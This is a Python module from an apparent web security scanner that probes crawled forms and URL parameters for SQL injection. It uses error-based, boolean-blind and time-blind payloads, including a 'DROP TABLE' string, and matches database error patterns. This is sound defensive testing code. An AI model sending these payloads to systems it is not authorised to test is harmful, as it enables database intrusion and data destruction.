"""DAST module: SQL Injection Testing (OWASP A05).

Detection techniques:
  1. Error-based  — SQL error strings leaked in response
  2. Boolean-based blind — response differs between TRUE and FALSE conditions
  3. Time-based blind  — response time differs with SLEEP/WAITFOR/pg_sleep
"""

import logging
import re
import time

import httpx

from ..crawler import CrawlResult

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# 1. Error-based payloads & patterns
# ---------------------------------------------------------------------------
ERROR_PAYLOADS = [
    "'",
    "\"",
    "' OR '1'='1' --",
    '" OR "1"="1',
    "' UNION SELECT NULL--",
    "' AND 1=CONVERT(int,(SELECT @@version))--",
    "1'1",
    "1 AND 1=1",
    "' OR 1=1#",
    "' OR 'x'='x",
    "') OR ('1'='1",
    "1' ORDER BY 1--",
    "1' ORDER BY 100--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "-1 OR 1=1",
    "-1' OR 1=1--",
    "1; DROP TABLE test--",
]

SQL_ERROR_PATTERNS = [
    re.compile(r"you have an error in your sql syntax", re.I),
    re.compile(r"warning.*\bmysql", re.I),
    re.compile(r"unclosed quotation mark", re.I),
    re.compile(r"quoted string not properly terminated", re.I),
    re.compile(r"pg_query\(\)", re.I),
    re.compile(r"pg_exec\(\)", re.I),
    re.compile(r"sqlite3\.OperationalError", re.I),
    re.compile(r"microsoft.*odbc.*driver", re.I),
    re.compile(r"oracle.*error", re.I),
    re.compile(r"ORA-\d{5}", re.I),
    re.compile(r"PostgreSQL.*ERROR", re.I),
    re.compile(r"mysql_fetch", re.I),
    re.compile(r"mysqli_", re.I),
    re.compile(r"SQL syntax.*MySQL", re.I),
    re.compile(r"valid MySQL result", re.I),
    re.compile(r"SQLSTATE\[", re.I),
    re.compile(r"syntax error at or near", re.I),
    re.compile(r"java\.sql\.SQLException", re.I),
    re.compile(r"JDBC", re.I),
    re.compile(r"Hibernate.*error", re.I),
    re.compile(r"org\.hibernate", re.I),
    re.compile(r"javax\.persistence", re.I),
]

# ---------------------------------------------------------------------------
# 2. Boolean-based blind pairs (TRUE condition, FALSE condition)
# ---------------------------------------------------------------------------
BOOLEAN_PAIRS = [
    ("' OR '1'='1' --", "' OR '1'='2' --"),
    ("' OR 1=1 --", "' OR 1=2 --"),
    ('" OR "1"="1" --', '" OR "1"="2" --'),
    ("1 OR 1=1", "1 OR 1=2"),
    ("' OR ''='", "' OR ''='x"),
]

# Minimum body-length difference ratio to consider a boolean-blind hit
BOOLEAN_DIFF_RATIO = 0.15

# ---------------------------------------------------------------------------
# 3. Time-based blind payloads  (target >= 3 s delay)
# ---------------------------------------------------------------------------
TIME_PAYLOADS = [
    ("' OR SLEEP(3) --", "mysql"),
    ("'; WAITFOR DELAY '0:0:3' --", "mssql"),
    ("' OR pg_sleep(3) --", "postgres"),
    ("1; SELECT SLEEP(3) --", "mysql"),
    ("1' AND (SELECT 1 FROM (SELECT SLEEP(3))a) --", "mysql"),
]

TIME_THRESHOLD = 2.5  # seconds — if response takes ≥ this, likely injected


def _detect_sql_error(text: str) -> str | None:
    for p in SQL_ERROR_PATTERNS:
        m = p.search(text)
        if m:
            return m.group()
    return None


def _similarity(a: str, b: str) -> float:
    """Quick length-based similarity ratio (0-1). Cheap proxy for difflib."""
    la, lb = len(a), len(b)
    if la == 0 and lb == 0:
        return 1.0
    return 1.0 - abs(la - lb) / max(la, lb)


def _send(client: httpx.Client, url: str, method: str, data: dict) -> httpx.Response | None:
    try:
        if method == "POST":
            return client.post(url, data=data)
        return client.get(url, params=data)
    except (httpx.RequestError, httpx.HTTPStatusError):
        return None


def _timed_send(client: httpx.Client, url: str, method: str, data: dict) -> tuple[httpx.Response | None, float]:
    t0 = time.monotonic()
    resp = _send(client, url, method, data)
    elapsed = time.monotonic() - t0
    return resp, elapsed


# ---------------------------------------------------------------------------
# Main entry point
# ---------------------------------------------------------------------------
def run_sqli(crawl_result: CrawlResult, target_url: str) -> list[dict]:
    """Test for SQL injection in forms and URL parameters."""
    findings: list[dict] = []
    found_targets: set[str] = set()  # avoid duplicate findings per target

    client = httpx.Client(
        timeout=10.0,
        follow_redirects=True,
        verify=False,
        headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"},
    )

    try:
        # ---- Forms ----
        for form in crawl_result.forms[:15]:
            text_fields = []
            base_data: dict[str, str] = {}
            for inp in form.inputs:
                name = inp.get("name")
                if not name:
                    continue
                inp_type = inp.get("type", "text")
                if inp_type in ("submit", "button", "image"):
                    continue
                if inp_type in ("hidden", "checkbox", "radio"):
                    base_data[name] = inp.get("value", "")
                else:
                    base_data[name] = "test"
                    text_fields.append(name)

            if not text_fields:
                continue

            sig = f"{form.action}|{form.method}"
            if sig in found_targets:
                continue

            for field in text_fields:
                if sig in found_targets:
                    break
                finding = _test_field(
                    client, form.action, form.method, base_data,
                    field, form.url,
                )
                if finding:
                    found_targets.add(sig)
                    findings.append(finding)

        # ---- URL parameters ----
        from urllib.parse import parse_qs, urlparse, urlunparse

        tested: set[str] = set()
        for page in crawl_result.pages[:15]:
            parsed = urlparse(page["url"])
            params = parse_qs(parsed.query)
            if not params:
                continue

            url_base = urlunparse(parsed._replace(query=""))
            if url_base in tested:
                continue
            tested.add(url_base)

            base_data = {k: v[0] for k, v in params.items()}
            for param_name in params:
                sig = f"{url_base}|GET"
                if sig in found_targets:
                    break
                finding = _test_field(
                    client, url_base, "GET", base_data,
                    param_name, page["url"],
                )
                if finding:
                    found_targets.add(sig)
                    findings.append(finding)
    finally:
        client.close()

    return findings


def _test_field(
    client: httpx.Client,
    action_url: str,
    method: str,
    base_data: dict[str, str],
    field: str,
    page_url: str,
) -> dict | None:
    """Run all SQLi techniques on a single field. Return a finding or None."""

    # --- 1. Error-based ---
    for payload in ERROR_PAYLOADS:
        data = {**base_data, field: payload}
        resp = _send(client, action_url, method, data)
        if resp is None:
            continue
        error = _detect_sql_error(resp.text)
        if error:
            return _make_finding(
                page_url, action_url, method, field, payload,
                technique="Error-based",
                evidence=f"SQL error detected: {error}",
            )

    # --- 2. Boolean-based blind ---
    # First get a baseline response with normal value
    baseline_data = {**base_data, field: "test123"}
    baseline_resp = _send(client, action_url, method, baseline_data)
    if baseline_resp is None:
        return None

    for true_payload, false_payload in BOOLEAN_PAIRS:
        true_data = {**base_data, field: true_payload}
        false_data = {**base_data, field: false_payload}
        true_resp = _send(client, action_url, method, true_data)
        false_resp = _send(client, action_url, method, false_data)
        if true_resp is None or false_resp is None:
            continue

        # The TRUE response should differ from FALSE,
        # and at least one of them should differ from baseline
        true_false_sim = _similarity(true_resp.text, false_resp.text)
        true_base_sim = _similarity(true_resp.text, baseline_resp.text)

        if true_false_sim < (1.0 - BOOLEAN_DIFF_RATIO) and true_base_sim < (1.0 - BOOLEAN_DIFF_RATIO):
            # Confirm: re-send the TRUE payload, it should still differ from FALSE
            confirm_resp = _send(client, action_url, method, true_data)
            if confirm_resp is None:
                continue
            confirm_sim = _similarity(confirm_resp.text, false_resp.text)
            if confirm_sim < (1.0 - BOOLEAN_DIFF_RATIO):
                return _make_finding(
                    page_url, action_url, method, field, true_payload,
                    technique="Boolean-based blind",
                    evidence=(
                        f"TRUE payload response length: {len(true_resp.text)}\n"
                        f"FALSE payload response length: {len(false_resp.text)}\n"
                        f"Similarity: {true_false_sim:.2%} (below {1.0 - BOOLEAN_DIFF_RATIO:.0%} threshold)"
                    ),
                )

    # --- 3. Time-based blind ---
    # Get baseline timing (2 requests for stability)
    _, t1 = _timed_send(client, action_url, method, baseline_data)
    _, t2 = _timed_send(client, action_url, method, baseline_data)
    base_time = max(t1, t2)

    # Only try time-based if baseline is fast enough
    if base_time < TIME_THRESHOLD:
        for payload, db_type in TIME_PAYLOADS:
            data = {**base_data, field: payload}
            resp, elapsed = _timed_send(client, action_url, method, data)
            if resp is None:
                continue
            if elapsed >= TIME_THRESHOLD and elapsed > base_time * 2:
                # Confirm with a second request
                _, elapsed2 = _timed_send(client, action_url, method, data)
                if elapsed2 >= TIME_THRESHOLD:
                    return _make_finding(
                        page_url, action_url, method, field, payload,
                        technique=f"Time-based blind ({db_type})",
                        evidence=(
                            f"Baseline response time: {base_time:.2f}s\n"
                            f"Injected response time: {elapsed:.2f}s (confirmed: {elapsed2:.2f}s)\n"
                            f"Delay threshold: {TIME_THRESHOLD}s"
                        ),
                    )

    return None


def _make_finding(
    page_url: str,
    action_url: str,
    method: str,
    field: str,
    payload: str,
    *,
    technique: str,
    evidence: str,
) -> dict:
    return {
        "tool": "dast_sqli",
        "rule_id": f"sql-injection-{technique.split()[0].lower()}",
        "file_path": action_url,
        "line_start": None,
        "line_end": None,
        "code_snippet": (
            f"Page: {page_url}\n"
            f"Target: {method} {action_url}\n"
            f"Parameter: {field}\n"
            f"Technique: {technique}\n"
            f"Payload: {payload}\n\n"
            f"{evidence}"
        ),
        "severity": "critical",
        "title": f"SQL Injection ({technique}) in '{field}' on {page_url}",
        "description": (
            f"A {technique} SQL injection vulnerability was detected in the '{field}' "
            f"parameter ({method} {action_url}). "
            f"Payload: {payload}. "
            "An attacker could read, modify, or delete database contents. "
            "Use parameterized queries or an ORM to prevent SQL injection."
        ),
    }
